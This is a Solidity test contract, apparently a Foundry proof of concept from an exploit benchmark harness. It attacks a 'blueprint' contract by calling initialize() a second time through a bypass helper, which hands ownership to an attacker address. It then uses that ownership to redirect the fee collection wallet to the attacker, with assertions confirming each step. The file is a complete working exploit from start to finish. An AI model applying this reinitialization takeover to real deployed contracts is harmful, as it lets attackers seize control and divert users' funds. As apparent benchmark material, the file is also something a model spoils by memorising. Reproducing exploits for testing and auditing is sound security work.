// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes memory data = abi.encodeWithSignature("initialize()");

        vm.prank(attacker);
        bool ok = _bypass("reinitializeBlueprintV5", address(blueprint), data);
        assertTrue(ok, "reinitialization did not succeed");

        assertEq(blueprint.owner(), attacker, "ownership not seized");

        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "onlyOwner call failed");
    }
}
